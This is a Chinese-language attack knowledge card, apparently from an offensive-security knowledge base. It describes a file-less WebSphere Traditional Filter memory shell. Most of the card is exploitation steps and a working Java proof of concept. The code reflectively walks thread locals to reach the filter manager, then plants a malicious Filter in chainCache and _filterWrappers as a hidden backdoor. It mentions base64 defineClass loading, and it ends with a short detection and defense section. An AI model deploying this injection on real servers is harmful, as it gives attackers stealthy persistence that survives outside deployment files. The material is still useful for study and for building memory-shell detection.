---
id: web-java-classloader-websphere-filter-memshell-chaincache-filterwrappers
title: WebSphere Traditional Filter 型内存马：反射改 chainCache 与 _filterWrappers 动态注册恶意 Filter（9.x ManagedObject 适配）
type: scenario
domain: web
path: web/java/classloader
technique: websphere-filter-memshell-chaincache-filterwrappers
aliases:
- WebSphere 内存马
- WebAppFilterManager 注入
- FilterChainContents chainCache
- FilterInstanceWrapper _filterWrappers
- WebSphere Filter 内存马
- WebContainerRequestState 取上下文
tags:
- java
- websphere
- memshell
- filter
- classloader
- reflection
- webcontainer
- persistence
severity: high
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V749
  verified_at: '2026-11-14T11:51:08+08:00'
  notes: 已对照原文与36张截图核对：chainCache/FilterChainContents(_filterNames/_hasFilters)、_filterWrappers/FilterInstanceWrapper、9.x ManagedObject<Filter> 构造器、_filterState=2 校验、wsThreadLocals→WebContainerRequestState 取上下文均与截图一致。原文未展示注入后恶意 Filter 实际命中请求的截图（仅调试到调用链与完整注入代码），confidence 已为 medium。9.0.5.14 仅为验证环境，原文未标注受影响版本区间，不设 affected_versions。与 Resin/Jetty/Tomcat/WebFlux Filter 内存马为不同容器实现，非重复。
---

## 一句话结论

在 WebSphere Traditional 中拿到任意 Java 代码执行后，可沿 `当前线程 wsThreadLocals → WebContainerRequestState.currentThreadsIExtendedRequest → ServletContext → WebAppImpl.context → filterManager` 拿到 `WebAppFilterManagerImpl`，反射创建恶意 Filter 的 `FilterChainContents` 放入 `chainCache`、创建 `FilterInstanceWrapper` 放入 `_filterWrappers` 并把 `_filtersDefined` 置 true，即可在不改 web.xml、不落文件的情况下把恶意 Filter 注册进请求链，形成随请求触发的内存马；9.x 中 `FilterInstanceWrapper` 构造器要求 `ManagedObject<Filter>`（旧版本为 `Filter`），需先 `context.createManagedObject(filter)` 转换并把 `_filterState` 置 2。

## 原理

- **WebSphere 的 Filter 调用链**：请求进入后 `WebAppFilterManager.doFilter → invokeFilters → getFilterChain(...) → getFilterChainContents(reqURI, processorName, dispatcherType, isInternal)`，请求类型为 `DispatcherType.REQUEST` 时从 `WebAppFilterManager` 的 `chainCache`（`Map<String, FilterChainContents>`，key 为 strippedUri）取出 `FilterChainContents`；若 `_hasFilters` 为真，遍历其 `_filterNames`，对每个名字调 `getFilterInstanceWrapper(name)` 从 `_filterWrappers`（`Hashtable<String, FilterInstanceWrapper>`）取包装对象，最终执行 `FilterInstanceWrapper._filterInstance.doFilter(...)`。
- **两个可注入的注册表**：内存马只需同时污染这两个结构——`chainCache` 决定「哪个 URL 会走过滤器链」，`_filterWrappers` 决定「过滤器名对应哪个实例」。`WebAppFilterManagerImpl` 中另有 `_filtersDefined` 标志，置 true 后 Filter 链才按已定义状态处理。
- **获取运行上下文**：WebSphere 把请求状态放在线程的 `wsThreadLocals` 数组里，找到 `WebContainerRequestState` 元素后取 `currentThreadsIExtendedRequest`（`SRTServletRequest`），再 `getServletContext()`；`ServletContext` 实现内的 `context` 字段即 `WebAppImpl`，其 `filterManager` 字段即目标 `WebAppFilterManagerImpl`。整个过程通过反射读私有字段完成，无需额外权限。
- **构造恶意链内容**：反射 `Class.forName("com.ibm.ws.webcontainer.filter.FilterChainContents").getDeclaredConstructor().newInstance()`，取其 `_filterNames`（ArrayList）加入恶意 Filter 名，`SetField(_hasFilters, true)`，`chainCache.put(url, filterChainContents)`。
- **构造 Filter 包装对象**：从 `filterManager` 取 `_filterWrappers` 与 `_evtSource`；9.x 的 `FilterInstanceWrapper(String, ManagedObject<Filter>, WebAppEventSource)` 会执行 `_filterInstance = filterMO.getObject()`，因此不能直接传 `Filter`，要用 `context.createManagedObject(filter)` 包一层（较早版本构造器直接收 `Filter`，需按目标版本适配）。随后反射把 `_filterState` 置 2（`FILTER_STATE_AVAILABLE`，`doFilter` 中校验 `_filterState == 2`），用 `new FilterConfig(name, (WebAppConfig) webAppConfig)` 并 `addMappingForUrlPatterns(EnumSet.of(REQUEST), true, url)` 设置映射，反射写入 `_filterConfig`，最后 `_filterWrappers.put(name, wrapper)` 并 `SetField(filterManager, "_filtersDefined", true)`。
- **类加载**：恶意 Filter 类可直接 `Thread.currentThread().getContextClassLoader().loadClass(name).newInstance()`；若类只存在于内存/base64，可反射调用 `ClassLoader.defineClass(byte[], int, int)` 先把字节码定义进 TCCL。
- **为什么隐蔽**：web.xml 与部署目录无任何变化，恶意 Filter 只存在于 JVM 堆内的 `chainCache`/`_filterWrappers`，随应用重启消失；每次命中注册 URL 都会执行，适合作为后门通道。

## 触发条件

- 目标为 WebSphere Traditional（原文验证环境 9.0.5.14；更早版本 `FilterInstanceWrapper` 构造器参数类型不同）。
- 攻击者已能在目标 Web 应用内执行任意 Java 代码（上传 JSP/Servlet、反序列化、表达式注入等），即内存马加载器本身有一个入口。
- 应用上下文已初始化且能取到 `ServletContext`（在 HTTP 请求线程内注入最直接）。
- 注入名与 URL 尚未在目标应用中被占用，且 `WebAppFilterManagerImpl` 的私有字段名与版本匹配（字段名可能随版本变化）。

## 利用步骤

1. 用调试或反编译确认目标版本 `FilterInstanceWrapper` 构造器签名（`ManagedObject<Filter>` 还是 `Filter`）及 `WebAppFilterManagerImpl` 字段名（`chainCache`、`_filterWrappers`、`_filtersDefined`、`_evtSource`、`webAppConfig`）。
2. 从当前请求线程取 `wsThreadLocals`，定位 `WebContainerRequestState`，取 `currentThreadsIExtendedRequest` → `ServletContext` → `context`（`WebAppImpl`）→ `filterManager`。
3. 反射构造 `FilterChainContents`，`_filterNames.add(恶意Filter名)`、`_hasFilters=true`，`chainCache.put(目标URL, fcc)`。
4. 实例化恶意 Filter（TCCL loadClass 或 defineClass），`createManagedObject` 包装后用 `FilterInstanceWrapper` 构造，反射设置 `_filterState=2`、`_filterConfig`（含 URL 映射），放入 `_filterWrappers`。
5. `SetField(filterManager,"_filtersDefined",true)`，访问目标 URL 验证恶意 Filter 生效（原文以打印/命令执行验证）。
6. 清理注入痕迹或按需注册多个 URL；重启后需重新注入。

## PoC

```java
// 关键步骤（完整代码见原文；按目标版本调整字段/构造器）
Object[] locals = (Object[]) GetField(Thread.currentThread(), "wsThreadLocals");
SRTServletRequest req = null;
for (Object o : locals) {
    if (o != null && o.getClass().getName().contains("WebContainerRequestState"))
        req = (SRTServletRequest) GetField(o, "currentThreadsIExtendedRequest");
}
ServletContext sc = req.getServletContext();
WebAppImpl ctx = (WebAppImpl) GetField(sc, "context");
WebAppFilterManagerImpl fm = (WebAppFilterManagerImpl) GetField(ctx, "filterManager");

Map<String, Object> chainCache = (Map<String, Object>) GetField(fm, "chainCache");
Object fcc = Class.forName("com.ibm.ws.webcontainer.filter.FilterChainContents")
        .getDeclaredConstructor().newInstance();
((ArrayList) GetField(fcc, "_filterNames")).add("HFilter");
SetField(fcc, "_hasFilters", true);
chainCache.put("/ccc", fcc);

Hashtable<String, FilterInstanceWrapper> wrappers =
        (Hashtable<String, FilterInstanceWrapper>) GetField(fm, "_filterWrappers");
Filter filter = (Filter) Thread.currentThread().getContextClassLoader()
        .loadClass("com.sso.HFilter").newInstance();
WebAppEventSource evt = (WebAppEventSource) GetField(fm, "_evtSource");
ManagedObject mo = ctx.createManagedObject(filter);          // 9.x 需要
FilterInstanceWrapper fiw = new FilterInstanceWrapper("HFilter", mo, evt);
SetField(fiw, "_filterState", 2);                            // FILTER_STATE_AVAILABLE
FilterConfig fc = new FilterConfig("HFilter", (WebAppConfig) GetField(fm, "webAppConfig"));
fc.addMappingForUrlPatterns(EnumSet.of(DispatcherType.REQUEST), true, "/ccc");
SetField(fiw, "_filterConfig", fc);
wrappers.put("HFilter", fiw);
SetField(fm, "_filtersDefined", true);
```

`GetField/SetField` 为沿类继承层级 `getDeclaredField + setAccessible` 的反射工具方法；恶意 Filter 类可用 `ClassLoader.defineClass` 从 base64 注入。原文在 WebSphere 9.0.5.14 环境（控制台 9043、应用 9443、调试 7777 端口）完成调用链调试并给出完整注入代码，未展示恶意 Filter 实际命中的请求截图。

## 变体与关联

- 版本差异：旧版 WebSphere 的 `FilterInstanceWrapper` 构造器直接接收 `Filter`，无需 `createManagedObject`；字段名与状态常量也可能不同，需按版本适配。
- 同类思路可用于 Servlet/Listener 型内存马：WebSphere 的 Servlet 注册表、监听器列表同样可反射污染；本卡仅覆盖 Filter 链。
- 关联其他容器 Filter 内存马：`[[web-java-component-tomcat-dynamic-filter-memshell]]`、`[[web-java-component-tomcat-filter-memshell-js-hijack-credential-theft]]`；类加载/agent 型内存马见 `web-java-classloader` 路径下各卡。
- 入口配合：本技术通常接在文件上传、反序列化或表达式注入之后，作为持久化/免杀后门。

## 检测与防御

- 检测：对比运行期 Filter 链与 web.xml/部署配置（出现配置中不存在的 Filter 名即告警）；内存马查杀工具/Java Agent 遍历 `WebAppFilterManager.chainCache`、`_filterWrappers` 中来源不明的 Filter 实例；JVM 类列表中出现无对应 class 文件的自定义 Filter；异常 URL 的 `doFilter` 行为与访问日志差异。
- 防御：及时修补可导致任意代码执行的入口（上传/反序列化/表达式），应用侧最小权限；启用 WebSphere 管理安全与审计；定期重启或使用官方/第三方内存马检测工具巡检；对 `ClassLoader.defineClass`、异常反射访问 `com.ibm.ws.webcontainer.*` 私有字段的行为做 RASP 监控。
